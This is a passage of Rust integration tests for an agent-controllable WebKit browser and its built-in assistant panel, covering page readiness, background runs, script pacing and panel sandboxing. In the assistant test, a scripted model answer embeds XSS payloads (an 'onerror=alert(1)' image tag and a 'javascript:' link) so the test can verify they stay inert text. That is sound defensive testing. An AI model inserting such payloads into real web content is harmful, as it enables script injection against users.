/// page A, a read of page B answers first; a read of page A waits its turn.
#[test]
#[ignore]
fn it263_calls_run_in_parallel_across_pages() {
    use serde_json::json;
    use std::io::{BufRead, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "parallel"}));
    let pa = a.ok("page.open", json!({"url": fx.url("/page?title=A")}))["page"].clone();
    let pb = a.ok("page.open", json!({"url": fx.url("/page?title=B")}))["page"].clone();
    let send = |a: &mut Agent, id: i64, method: &str, params: Value| {
        let req = json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params});
        writeln!(a.reader.get_mut(), "{req}").unwrap();
    };
    let started = std::time::Instant::now();
    send(
        &mut a,
        100,
        "wait.text",
        json!({"page": pa, "text": "never there", "timeout_ms": 2000}),
    );
    send(&mut a, 101, "tree.read", json!({"page": pb}));
    send(&mut a, 102, "tree.read", json!({"page": pa}));
    let mut order = vec![];
    let mut first_ms = 0;
    while order.len() < 3 {
        let mut line = String::new();
        a.reader.read_line(&mut line).unwrap();
        let res: Value = serde_json::from_str(&line).unwrap();
        if let Some(id) = res.get("id").and_then(Value::as_i64) {
            if order.is_empty() {
                first_ms = started.elapsed().as_millis();
            }
            order.push(id);
        }
    }
    assert_eq!(
        order,
        vec![101, 100, 102],
        "B doesn't wait for A's wait; A's read waits its turn"
    );
    assert!(first_ms < 1500, "page B answered after {first_ms} ms");
    app.quit();
}

/// IT-264: a load is handed over when the page is ready, not when WebKit says it loaded: a busy skeleton is
/// waited out; content that comes late is learned as a site ready hook (`wait.selector` proposes it, `notes.add`
/// keeps it) and later loads wait for it; a hook that never matches gives up, saying what it waited for.
#[test]
#[ignore]
fn it264_pages_are_handed_over_ready() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_READY_MAX_MS", "4000")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "ready"}));

    let opened = a.ok("page.open", json!({"url": fx.url("/ready/skeleton")}));
    let p = opened["page"].clone();
    assert_eq!(opened["readiness"]["ready"], true, "{opened}");
    assert!(
        opened["readiness"]["ms"].as_u64().unwrap() >= 1200,
        "{opened}"
    );
    let text = a.ok("tree.read", json!({"page": p}))["text"].clone();
    assert!(text.as_str().unwrap().contains("Loaded content"), "{text}");

    // Late content, no busy marker: handed over early; waiting for it proposes a hook.
    let nav = a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/ready/late")}),
    );
    assert_eq!(nav["readiness"]["ready"], true);
    let waited = a.ok(
        "wait.selector",
        json!({"page": p, "selector": "#late", "timeout_ms": 5000}),
    );
    let hook = waited["ready_hook"].clone();
    assert_eq!(hook["kind"], "ready", "{waited}");
    assert_eq!(hook["rule"]["wait_for"], "#late");
    assert!(
        hook["scope"]["prefix"]
            .as_str()
            .unwrap()
            .ends_with("/ready/"),
        "{hook}"
    );
    a.ok("notes.add", json!({"note": hook}));
    let nav = a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/ready/late")}),
    );
    assert_eq!(nav["readiness"]["ready"], true, "{nav}");
    assert!(
        nav["readiness"]["ms"].as_u64().unwrap() >= 2000,
        "the hook waited: {nav}"
    );
    let text = a.ok("tree.read", json!({"page": p}))["text"].clone();
    assert!(text.as_str().unwrap().contains("Late content"), "{text}");
    // Saved once: the same wait proposes nothing again.
    let again = a.ok(
        "wait.selector",
        json!({"page": p, "selector": "#late", "timeout_ms": 1000}),
    );
    assert!(again.get("ready_hook").is_none(), "{again}");

    // The hook covers /ready/*: on a page where it never matches, the load is handed over not ready.
    let nav = a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/ready/never")}),
    );
    assert_eq!(nav["readiness"]["ready"], false, "{nav}");
    assert!(
        nav["readiness"]["waiting_for"]
            .as_str()
            .unwrap()
            .contains("#late"),
        "{nav}"
    );
    app.quit();
}

/// IT-346: a page isn't handed over while a data request of its own is in flight: content that a slow
/// request brings is there, with or without a busy marker; a page that shows nothing yet gets time to show
/// something; a page that came with its text is handed over soon, saying its site's request is still in flight.
#[test]
#[ignore]
fn it346_ready_waits_for_requests_in_flight() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let read = |a: &mut Agent, p: &Value| a.ok("tree.read", json!({"page": p}))["text"].to_string();

    // A request slower than any quiet window, and nothing on the page says it is loading.
    for path in ["/ready/data?d=900", "/ready/data?d=900&busy=1"] {
        let opened = a.ok("page.open", json!({"url": fx.url(path)}));
        assert_eq!(opened["readiness"]["ready"], true, "{path}: {opened}");
        assert!(
            opened["readiness"]["ms"].as_u64().unwrap() >= 700,
            "{path}: {opened}"
        );
        assert!(opened["readiness"].get("in_flight").is_none(), "{opened}");
        let text = read(&mut a, &opened["page"]);
        assert!(text.contains("Data arrived"), "{path}: {text}");
    }

    // Nothing shown and nothing in flight for over a second: not handed over as an empty page.
    let opened = a.ok("page.open", json!({"url": fx.url("/ready/empty?ms=1200")}));
    assert_eq!(opened["readiness"]["ready"], true, "{opened}");
    let text = read(&mut a, &opened["page"]);
    assert!(text.contains("Shown after a pause"), "{opened} {text}");

    // A page with its own text isn't held for long: handed over within the request's 3 s, and the answer says a
    // request of the site was still in flight.
    let opened = a.ok(
        "page.open",
        json!({"url": fx.url("/ready/data?d=3000&text=1")}),
    );
    assert_eq!(opened["readiness"]["ready"], true, "{opened}");
    assert_eq!(opened["readiness"]["in_flight"], 1, "{opened}");
    assert!(
        opened["readiness"]["ms"].as_u64().unwrap() < 2500,
        "{opened}"
    );
    // The same page with a quick request is whole when handed over, and says nothing of requests.
    let opened = a.ok(
        "page.open",
        json!({"url": fx.url("/ready/data?d=100&text=1")}),
    );
    assert!(opened["readiness"].get("in_flight").is_none(), "{opened}");
    let text = read(&mut a, &opened["page"]);
    assert!(text.contains("Data arrived"), "{text}");
    app.quit();
}

/// IT-347: a run nobody is meant to watch (the harness's `PUROWSER_BACKGROUND=1`) shows nothing on the user's
/// screen (the keyboard and sound: IT-351): the browser's window, a second one, the settings and bookmarks windows, and an agent's tab being
/// watched are all on screen for WebKit and transparent for the user; pages in them still load.
/// (`PUROWSER_BACKGROUND=shown` keeps the windows where a person can watch them: not launched here, it would show.)
#[test]
#[ignore]
fn it347_background_runs_show_no_windows() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let seen = |app: &mut App| app.state()["seen_windows"].as_u64().unwrap();
    assert_eq!(seen(&mut app), 0, "the browser's window");
    // On screen all the same: pages paint and run.
    let on_screen = app.call(Command::VisibleWindows);
    assert!(
        on_screen.as_array().is_some_and(|w| !w.is_empty()),
        "{on_screen}"
    );
    for (what, open, close) in [
        (
            "settings",
            Command::SettingsWindow {
                action: "open".into(),
            },
            Command::SettingsWindow {
                action: "close".into(),
            },
        ),
        (
            "bookmarks",
            Command::BookmarksWindow {
                action: "open".into(),
            },
            Command::BookmarksWindow {
                action: "close".into(),
            },
        ),
    ] {
        app.call(open);
        std::thread::sleep(Duration::from_millis(300));
        assert_eq!(seen(&mut app), 0, "the {what} window");
        app.call(close);
    }
    // An agent's page loads in it, and a second window stays unseen too.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let opened = a.ok("page.open", json!({"url": fx.url("/page?title=Agent")}));
    assert_eq!(opened["title"], "Agent", "{opened}");
    app.call(Command::MenuAction {
        selector: "newWindow:".into(),
    });
    app.until("a second window", |s| {
        s["windows"].as_array().is_some_and(|w| w.len() == 2)
    });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(seen(&mut app), 0, "a second window");
    app.quit();

    // A headless host shows nothing either, whichever tab is its active one: an agent's tab shown through the
    // agent stage (as when the user watches it) was on the screen, opaque, over the host's transparent window.
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_HEADLESS", "1")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    a.ok("page.open", json!({"url": fx.url("/page?title=Agent")}));
    let agent_tab = app.state()["windows"][0]["tabs"]
        .as_array()
        .and_then(|tabs| tabs.iter().find(|t| t["title"] == "Agent"))
        .and_then(|t| t["id"].as_u64())
        .expect("the agent's tab");
    app.call(Command::SelectTab { tab: agent_tab });
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(
        seen(&mut app),
        0,
        "a headless host with an agent's tab active"
    );
    app.quit();
}

/// IT-348: an agent's script's calls run side by side, at a pace a site can take, and a refused page isn't taken for
/// its content. Pages opened at once (`Promise.all`) load a few at a time: the first ones together,
/// the later ones one per turn of their origin. The navigation limit says how to raise it. A page whose own data
/// request the site refused is asked for again in a script and comes back whole; opened by hand, its answer says
/// what was refused.
#[test]
#[ignore]
fn it348_scripts_run_calls_side_by_side() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let times = |path: &str| -> Vec<u128> {
        serde_json::from_str(&ureq_get(&fx.url(&format!("/wfpp/__times?prefix={path}")))).unwrap()
    };
    let open_all = "const out = await Promise.all(args.urls.map(async (u) => { \
                    const p = await browser.open(u); return await p.read(); })); result(out);";

    // Twelve pages asked for at once. (The fixture's log is the process's: only this test's part counts.)
    let earlier = times("/wfpp/item/").len();
    let urls: Vec<String> = (1..=12)
        .map(|i| fx.url(&format!("/wfpp/item/{i}")))
        .collect();
    let r = a.ok(
        "script.run",
        json!({"source": open_all, "args": {"urls": urls}}),
    );
    let out = r["result"].as_array().expect("a list").clone();
    for (i, text) in out.iter().enumerate() {
        let name = format!("Item {}", i + 1);
        assert!(
            text.as_str().is_some_and(|t| t.contains(&name)),
            "{name}: {text}"
        );
    }
    assert_eq!(r["navigations"], 12, "{r}");
    let mut came = times("/wfpp/item/")[earlier..].to_vec();
    came.sort();
    assert_eq!(came.len(), 12, "{came:?}");
    // Side by side: one after another, each would wait for the one before to be ready (300 ms of quiet alone).
    assert!(
        came[2] - came[0] < 300,
        "the first three went out together: {came:?}"
    );
    // At their origin's pace: six may go at once, then one every 300 ms.
    assert!(
        came[11] - came[0] >= 1500,
        "the later ones took turns: {came:?}"
    );

    // The navigation limit: the call past it fails, and says how to get more.
    let four: Vec<String> = (21..=24)
        .map(|i| fx.url(&format!("/wfpp/item/{i}")))
        .collect();
    let over = a.call(
        "script.run",
        json!({"source": open_all, "args": {"urls": four}, "max_navigations": 3}),
    );
    assert!(over.is_err(), "{over:?}");
    assert!(
        a.last_error.to_string().contains("max_navigations"),
        "{}",
        a.last_error
    );
    app.call(Command::ForgetRefusals);

    // A page whose own data request the site refuses once. In a script it is asked for again, after a wait, and
    // comes back whole.
    let fed = fx.url("/wfpp/fed/item/1?fail=1&k=it348a");
    let r = a.ok(
        "script.run",
        json!({"source": open_all, "args": {"urls": [fed]}}),
    );
    let text = r["result"][0].to_string();
    assert!(
        text.contains("in stock") && !text.contains("unknown"),
        "{text}"
    );
    let asked = times("/wfpp/fed/api/1");
    assert_eq!(asked.len(), 2, "refused, then answered: {asked:?}");
    assert!(asked[1] - asked[0] >= 950, "after a wait: {asked:?}");
    app.call(Command::ForgetRefusals);
    // Opened by hand, it is handed over as the site left it, and the answer says what was refused.
    let opened = a.ok(
        "page.open",
        json!({"url": fx.url("/wfpp/fed/item/2?fail=1&k=it348b")}),
    );
    assert_eq!(opened["refused"], 1, "{opened}");
    let text = a.ok("tree.read", json!({"page": opened["page"]}))["text"].to_string();
    assert!(text.contains("unknown (429)"), "{text}");
    app.quit();
}

/// IT-349: the address of the link under the pointer shows at the bottom left of the page area, and goes when the
/// pointer leaves the link, the tab changes or the page goes elsewhere. An agent's tab shows none.
/// (In a run nobody watches no real pointer move reaches a page: its window never really is key,. The hook
/// tells the window what WebKit's hit test would. That WebKit reports the link was seen with a window really key.)
#[test]
#[ignore]
fn it349_link_under_the_pointer_shows_its_address() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/wfpp/list?n=3")]);
    app.wait(None, "finished", 0);
    let shown = |s: &Value| s["windows"][0]["link_shown"].clone();
    assert!(shown(&app.state()).is_null());
    // The window turns key first: a page in a window that isn't key takes no hover (as on macOS everywhere).
    app.call(Command::Key {
        key: "\u{1b}".into(),
        modifiers: String::new(),
        key_code: Some(53),
    });
    // The pointer onto `selector`, until the strip shows what is wanted. Again when it doesn't: a window that just
    // turned key hovers its page where the real pointer is, which can come after the test's move.
    let hover = |app: &mut App, selector: &str, want: &dyn Fn(&Value) -> bool, what: &str| {
        for _ in 0..25 {
            app.call(Command::HoverPage {
                selector: selector.into(),
            });
            std::thread::sleep(Duration::from_millis(150));
            if want(&shown(&app.state())) {
                return;
            }
        }
        panic!("{what}: {}", shown(&app.state()));
    };
    let item = |i: u32| fx.url(&format!("/wfpp/item/{i}?variant="));
    let second = item(2);
    hover(
        &mut app,
        "li:nth-child(2) a",
        &|s| *s == second.as_str(),
        "the link's address",
    );
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }
    // Off the link: gone.
    hover(&mut app, "h1", &Value::is_null, "no address off a link");
    // Shown again, then the page goes elsewhere: the link went with its document.
    let first_link = item(1);
    hover(
        &mut app,
        "li:nth-child(1) a",
        &|s| *s == first_link.as_str(),
        "another link's address",
    );
    let since = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/wfpp/list?n=2"),
    });
    app.wait(None, "finished", since);
    app.until("gone with the document", |s| shown(s).is_null());
    // And when another tab is shown: that page's link isn't this one's.
    hover(
        &mut app,
        "li:nth-child(2) a",
        &|s| *s == second.as_str(),
        "shown on the new document",
    );
    app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Other")),
        owner: None,
        background: None,
    });
    app.until("gone with the tab", |s| shown(s).is_null());

    // An agent's hover over a link in its own tab shows nothing to the user.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/wfpp/list?n=3")}))["page"].clone();
    a.ok(
        "act.hover",
        json!({"page": p, "target": {"selector": "li:nth-child(1) a"}}),
    );
    std::thread::sleep(Duration::from_millis(300));
    assert!(shown(&app.state()).is_null(), "{}", shown(&app.state()));
    app.quit();
}

/// IT-350: the key WebKit wraps sites' stored `CryptoKey`s with is the profile's. A page stores a
/// non-extractable key in IndexedDB and reads it back; the key is in the profile, sealed (`webcrypto-key.json`), so
/// another launch still opens what the site stored. Refused the profile's key, the page's store fails, and the key
/// is asked for once, not at every try.
#[test]
#[ignore]
fn it350_stored_crypto_keys_use_the_profiles_key() {
    let fx = Fixtures::start();
    let title = |s: &Value| s["windows"][0]["tabs"][0]["title"].clone();
    let go = |app: &mut App, mode: &str| {
        let since = app.seq();
        app.call(Command::Navigate {
            text: fx.url(&format!("/webcrypto?mode={mode}")),
        });
        app.wait(None, "finished", since);
    };
    let asked = |app: &mut App| {
        app.call(Command::Passwords {
            action: "keys:asked".into(),
        })
        .as_u64()
        .unwrap()
    };

    let mut app = App::launch(&[&fx.url("/webcrypto?mode=store")]);
    app.wait(None, "finished", 0);
    app.until("a key stored", |s| title(s) == "ok stored");
    let file =
        std::fs::read_to_string(app.profile().join("webcrypto-key.json")).expect("the key's file");
    assert!(file.contains("sealed"), "{file}");
    go(&mut app, "read");
    app.until("read back", |s| title(s) == "ok read hello");
    let profile = app.quit_keep_profile();

    // Another launch: what the site stored still opens, with the key from the profile.
    let mut app = App::launch_env_in(profile, &[&fx.url("/webcrypto?mode=read")], &[]);
    app.wait(None, "finished", 0);
    app.until("read back after a relaunch", |s| {
        title(s) == "ok read hello"
    });
    let profile = app.quit_keep_profile();

    // The profile's key refused: the page's store fails, and nothing asks again at the next try.
    let mut app = App::launch_env_in(profile, &[&fx.url("/page?title=Start")], &[]);
    app.wait(None, "finished", 0);
    app.call(Command::Passwords {
        action: "keys:deny".into(),
    });
    let before = asked(&mut app);
    for _ in 0..2 {
        go(&mut app, "store");
        app.until("the store fails", |s| {
            title(s).as_str().is_some_and(|t| t.starts_with("failed"))
        });
    }
    assert_eq!(asked(&mut app) - before, 1, "asked once");
    app.quit();
}

/// IT-351: a browser nobody watches never takes the user's keyboard and makes no sound. A key sent to it:
/// its window plays key for the browser itself, the system's front app and keyboard focus stay the user's, and the
/// key nothing takes asks for no alert sound; a test's browser couldn't play one anyway.
#[test]
#[ignore]
fn it351_unseen_browser_takes_no_keyboard_and_makes_no_sound() {
    let fx = Fixtures::start();
    // The front app's bundle, as the system names it (the user may switch apps meanwhile: only that it is never
    // the browser under test, a build under `target/`).
    let front = || {
        let run = |args: &[&str]| {
            let out = std::process::Command::new("lsappinfo")
                .args(args)
                .output()
                .expect("lsappinfo");
            String::from_utf8_lossy(&out.stdout).trim().to_string()
        };
        let asn = run(&["front"]);
        run(&["info", "-only", "bundlepath", &asn])
    };
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    assert!(
        !front().contains("/target/"),
        "in front at launch: {}",
        front()
    );
    // No sound either way: the alert is off in a test's browser before any key goes out (checked first: a key sent
    // without it would be heard).
    assert_eq!(app.state()["muted"], true, "the alert sound is off");
    app.eval(
        "window.__k = []; document.addEventListener('keydown', (e) => __k.push(e.key + ':' + e.isTrusted), true); 1",
    );

    // Escape on a page with nothing to cancel: the command nothing takes. (A first one may go to the page's load.)
    for _ in 0..3 {
        app.call(Command::Key {
            key: "\u{1b}".into(),
            modifiers: String::new(),
            key_code: Some(53),
        });
        std::thread::sleep(Duration::from_millis(300));
        if app.state()["kept_beeps"].as_u64().unwrap() >= 1 {
            break;
        }
    }
    // The key itself reached the page, as the user's would.
    assert!(
        app.eval("__k.join(' ')").starts_with("Escape:true"),
        "the page saw: {}",
        app.eval("__k.join(' ')")
    );
    let state = app.state();
    assert_eq!(state["app_active"], true, "it plays active for itself");
    assert_eq!(state["windows"][0]["key"], true, "and its window key");
    assert!(
        state["kept_beeps"].as_u64().unwrap() >= 1,
        "the key nothing handled asked for no sound: {}",
        state["kept_beeps"]
    );
    assert_eq!(state["muted"], true, "and the alert stayed off");
    assert_ne!(
        state["holds_keyboard"], true,
        "the system's keyboard focus stays with the user's app"
    );
    assert!(
        !front().contains("/target/"),
        "the user's front app stays theirs: {}",
        front()
    );
    app.quit();
}

/// IT-352: a page in element full screen is WebKit's to place. WebKit moves the page's view into a full-screen
/// window of its own; a refresh of the browser window (a paused video's tab loses its sound icon) gave the view the
/// window's page area again, and the picture slid down and lost its bottom, on every site. The test does to the view
/// what WebKit does (a real full screen would take over the user's display): a refresh leaves it alone, and when it
/// comes back it is placed again.
#[test]
#[ignore]
fn it352_a_page_in_full_screen_is_left_where_webkit_put_it() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/page?title=Video")]);
    app.wait(None, "finished", 0);
    let view = |app: &mut App| app.state()["windows"][0]["page_view"].clone();
    let placed = view(&mut app);
    assert_eq!(placed["in_content"], true, "{placed}");

    app.call(Command::PretendFullScreen { on: true });
    // A refresh of the window, as the end of the page's sound brings one: here a new title.
    app.eval("document.title = 'Paused'; 1");
    app.until("the tab took the title", |s| {
        s["windows"][0]["tabs"][0]["title"] == "Paused"
    });
    let held = view(&mut app);
    assert_eq!(
        (&held["w"], &held["h"], &held["in_content"]),
        (&json!(1234.0), &json!(777.0), &json!(false)),
        "where WebKit put it: {held}"
    );

    // Given back: placed in the page area again.
    app.call(Command::PretendFullScreen { on: false });
    assert_eq!(view(&mut app), placed, "placed again");
    app.quit();
}

/// IT-353: the built-in assistant's panel is a page of the browser's own, beside the page area. It
/// opens from the toolbar and takes room from the page area; its words come from the browser; it follows the tab it
/// sits beside; an answer sent in pieces reaches it piece by piece; it can load nothing from outside and go nowhere
/// else; closed, nothing of it remains: the page area has its room back and the page's process is gone. Turned off
/// (`PUROWSER_ASSISTANT=0`), the button does nothing.
#[test]
#[ignore]
fn it353_assistant_panel() {
    let fx = Fixtures::start();
    let panel = |s: &Value| s["windows"][0]["assistant"].clone();
    let page_w = |s: &Value| s["windows"][0]["page_view"]["w"].as_f64().unwrap();

    // Turned off: no panel.
    let mut app = App::launch_env(
        &[&fx.url("/page?title=Shop")],
        &[("PUROWSER_ASSISTANT", "0")],
    );
    app.wait(None, "finished", 0);
    app.call(Command::Click {
        control: "assistant".into(),
    });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        panel(&app.state()),
        Value::Null,
        "off: the button does nothing"
    );
    app.quit();

    let mut app = App::launch_env(
        &[&fx.url("/page?title=Shop")],
        &[("PUROWSER_ASSISTANT", "1")],
    );
    app.wait(None, "finished", 0);
    let before = page_w(&app.state());
    assert_eq!(panel(&app.state()), Value::Null, "closed until asked for");

    app.call(Command::Click {
        control: "assistant".into(),
    });
    let state = app.until("the panel's page is ready", |s| panel(s)["ready"] == true);
    let process = panel(&state)["process"]
        .as_i64()
        .expect("the panel's page process");
    let width = panel(&state)["width"].as_f64().unwrap();
    assert!(
        width > 200.0 && (page_w(&state) - (before - width - 6.0)).abs() < 1.0,
        "the page area gives the panel its room: {} of {before}, the panel {width}",
        page_w(&state)
    );
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    // Its words are the browser's, and it shows the tab it sits beside.
    assert_eq!(
        ask(
            &mut app,
            "return document.querySelector('.head h1').textContent"
        ),
        "Paw"
    );
    assert_eq!(
        ask(
            &mut app,
            "return document.querySelector('.sight .page').textContent + ' | ' + document.querySelector('.sight .site').textContent"
        ),
        "Shop | 127.0.0.1"
    );
    // It follows the tab.
    let since = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/page?title=Kettles"),
    });
    app.wait(None, "finished", since);
    let mut shown = String::new();
    for _ in 0..40 {
        shown = ask(
            &mut app,
            "return document.querySelector('.sight .page').textContent",
        );
        if shown == "Kettles" {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(shown, "Kettles", "the panel follows the tab's page");
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }

    // An answer in pieces arrives piece by piece (a model's answer will come this way).
    let pieces = ask(
        &mut app,
        "const t0 = performance.now(); const r = await fetch('test/pieces?gap=250'); const reader = r.body.getReader();          const at = []; for (;;) { const { done } = await reader.read(); if (done) break; at.push(Math.round(performance.now() - t0)); }          return JSON.stringify(at);",
    );
    let at: Vec<f64> = serde_json::from_str(&pieces).unwrap_or_else(|_| panic!("pieces: {pieces}"));
    assert_eq!(at.len(), 4, "four pieces: {pieces}");
    assert!(
        at.windows(2).all(|w| w[1] - w[0] > 120.0) && at[3] > 800.0,
        "each piece when it was sent, not all at the end: {pieces}"
    );

    // Nothing from outside, and nowhere else.
    let outside = fx.url("/page?title=Outside");
    assert_eq!(
        ask(
            &mut app,
            &format!(
                "try {{ await fetch('{outside}'); return 'loaded'; }} catch (e) {{ return 'refused'; }}"
            )
        ),
        "refused",
        "the panel's page loads nothing from outside"
    );
    ask(
        &mut app,
        &format!("location.href = '{outside}'; return 'asked';"),
    );
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(
        ask(&mut app, "return location.protocol"),
        "purowser-assistant:",
        "it stays at home"
    );
    assert_eq!(
        panel(&app.state())["process"].as_i64(),
        Some(process),
        "the same page, still there"
    );

    // Closed from its own button: the room is back, the process gone.
    ask(
        &mut app,
        "document.querySelector('.head [aria-label=\"Close Paw\"]').click(); return 'pressed';",
    );
    let state = app.until("the panel is closed", |s| panel(s) == Value::Null);
    assert!(
        (page_w(&state) - before).abs() < 1.0,
        "the page area has its room back"
    );
    let gone = (0..100).any(|_| {
        std::thread::sleep(Duration::from_millis(100));
        // No such process (`kill -0` fails).
        !std::process::Command::new("kill")
            .args(["-0", &process.to_string()])
            .stderr(std::process::Stdio::null())
            .status()
            .is_ok_and(|s| s.success())
    });
    assert!(gone, "the panel's page process {process} is gone");
    app.quit();
}

/// IT-354: the assistant answers in its panel: pi's agent loop runs in the panel's page, here with a scripted
/// model (only a test build can hand the page one). Without a model the composer is off and says why. A question is
/// shown, the answer is written as it comes, and what the model wrote is never markup: its Markdown becomes nodes,
/// its HTML stays text, a web link is a button that opens a tab of the user's, any other address is plain text. An
/// answer can be stopped.
#[test]
#[ignore]
fn it354_assistant_answers_from_a_scripted_model() {
    use serde_json::json;
    let fx = Fixtures::start();
    let panel = |s: &Value| s["windows"][0]["assistant"].clone();
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let open = |app: &mut App| {
        app.call(Command::Click {
            control: "assistant".into(),
        });
        app.until("the panel's page is ready", |s| panel(s)["ready"] == true);
    };
    let mut app = App::launch_env(
        &[&fx.url("/page?title=Shop")],
        &[("PUROWSER_ASSISTANT", "1")],
    );
    app.wait(None, "finished", 0);

    // No model: the composer is off and says why.
    open(&mut app);
    assert_eq!(
        ask(
            &mut app,
            "return [document.querySelector('.compose textarea').disabled, document.querySelector('.compose .send').disabled, document.querySelector('.compose .hint').textContent].join('|')"
        ),
        "true|true|Paw needs a model to answer. Sign in to use the one in your ChatGPT plan."
    );
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel is closed", |s| panel(s) == Value::Null);

    let linked = fx.url("/page?title=Linked");
    app.call(Command::AssistantScript {
        script: json!({
            "tokens_per_second": 120,
            "responses": [
                { "blocks": [{ "text": format!(
                    "The page sells a **kettle**.\n\n- Model `K-417`\n- Price 37 euros\n\n<img src=x onerror=alert(1)> See [the shop]({linked}) or [this](javascript:alert(1))."
                ) }] },
                { "blocks": [{ "text": "One two three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen sixteen seventeen eighteen nineteen twenty twenty-one twenty-two twenty-three twenty-four twenty-five twenty-six twenty-seven twenty-eight twenty-nine thirty." }] },
            ],
        }),
    });
    open(&mut app);
    assert_eq!(
        ask(
            &mut app,
            "return [document.querySelector('.compose textarea').disabled, document.querySelector('.compose .hint').hidden].join('|')"
        ),
        "false|true",
        "with a model the composer is on"
    );

    // A question, and the answer as it comes: its length is sampled while it is written.
    let lengths = ask(
        &mut app,
        "const input = document.querySelector('.compose textarea'); input.value = 'What does this page sell?'; \
         input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); \
         const seen = []; for (let i = 0; i < 200; i++) { await new Promise((r) => setTimeout(r, 40)); \
         const a = document.querySelector('.answer'); seen.push(a ? a.textContent.length : 0); \
         if (document.querySelector('.compose .send').dataset.state === 'send' && a) break; } \
         return JSON.stringify(seen);",
    );
    let seen: Vec<usize> =
        serde_json::from_str(&lengths).unwrap_or_else(|_| panic!("lengths: {lengths}"));
    let last = *seen.last().unwrap();
    assert!(
        seen.iter()
            .filter(|n| **n > 0 && **n < last)
            .collect::<std::collections::BTreeSet<_>>()
            .len()
            >= 2,
        "the answer grows as it comes: {lengths}"
    );
    let drawn = ask(
        &mut app,
        "const a = document.querySelector('.answer'); return JSON.stringify({ asked: document.querySelector('.asked').textContent, \
         strong: [...a.querySelectorAll('strong')].map((n) => n.textContent), items: [...a.querySelectorAll('li')].map((n) => n.textContent), \
         code: [...a.querySelectorAll('code')].map((n) => n.textContent), images: document.querySelectorAll('img').length, \
         scripts: document.querySelectorAll('.talk script, .talk iframe, .talk a').length, \
         links: [...a.querySelectorAll('button.link')].map((n) => n.textContent + ' -> ' + n.title), text: a.textContent });",
    );
    let drawn: Value = serde_json::from_str(&drawn).unwrap_or_else(|_| panic!("{drawn}"));
    assert_eq!(drawn["asked"], "What does this page sell?");
    assert_eq!(drawn["strong"], json!(["kettle"]));
    assert_eq!(drawn["items"], json!(["Model K-417", "Price 37 euros"]));
    assert_eq!(drawn["code"], json!(["K-417"]));
    assert_eq!(
        (&drawn["images"], &drawn["scripts"]),
        (&json!(0), &json!(0)),
        "the model's HTML is never markup: {drawn}"
    );
    assert!(
        drawn["text"]
            .as_str()
            .unwrap()
            .contains("<img src=x onerror=alert(1)>"),
        "it stays text: {drawn}"
    );
    assert_eq!(
        drawn["links"],
        json!([format!("the shop -> {linked}")]),
        "only a web address is a link: {drawn}"
    );
    assert!(
        drawn["text"].as_str().unwrap().contains("or this."),
        "another address is plain text: {drawn}"
    );

    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }
    // The link opens a tab of the user's.
    ask(
        &mut app,
        "document.querySelector('.answer button.link').click(); return 'pressed';",
    );
    let state = app.until("the linked page opened in a new tab", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.len() == 2 && t.iter().any(|t| t["title"] == "Linked"))
    });
    let tab = state["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["title"] == "Linked")
        .unwrap()
        .clone();
    assert_eq!(tab["owner"], "human", "a tab of the user's: {tab}");

    // An answer can be stopped: the button turns into Stop while it is written.
    let stopped = ask(
        &mut app,
        "const input = document.querySelector('.compose textarea'); input.value = 'Count.'; input.dispatchEvent(new Event('input')); \
         const go = document.querySelector('.compose .send'); go.click(); \
